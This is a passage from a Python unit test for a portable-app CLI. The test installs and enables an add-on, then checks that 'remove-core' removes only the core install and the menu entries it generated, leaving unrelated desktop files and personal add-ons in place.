        self.assertTrue((unpacked / "layer/.addons-previous").is_dir())
        self.cli("create", "mine", program=alone)
        path = mk(self.home / "ow.tar.gz", [("ow/portable.json", nice("ow", menu=[{"action": "start", "label": "Ow"}]), 0o644)])
        self.cli("addon", "install", str(path), "--yes", program=alone)
        self.cli("addon", "enable", "ow", program=alone)
        self.assertTrue(self.marked())
        someone = self.data / "applications/someone-else.desktop"
        someone.write_text("[Desktop Entry]\nExec=x\n")
        preview = self.cli("remove-core", "--preview", program=alone)
        self.assertIn(f"Would remove {unpacked}", preview)
        self.assertIn("prime-addon-ow--menu-start.desktop", preview)
        self.cli("remove-core", program=alone)
        self.assertFalse(unpacked.exists())
        self.assertEqual(self.marked(), [], "no menu entry is left pointing at the removed Core")
        self.assertEqual(list((self.home / ".local/state/prime").glob("addon-integrations/*")), [])
        self.assertTrue(someone.is_file())
        self.assertTrue((self.personal / "mine/portable.json").is_file(), "personal add-ons stay")
        self.assertTrue((self.personal / "ow/portable.json").is_file())


if __name__ == "__main__":
    unittest.main()
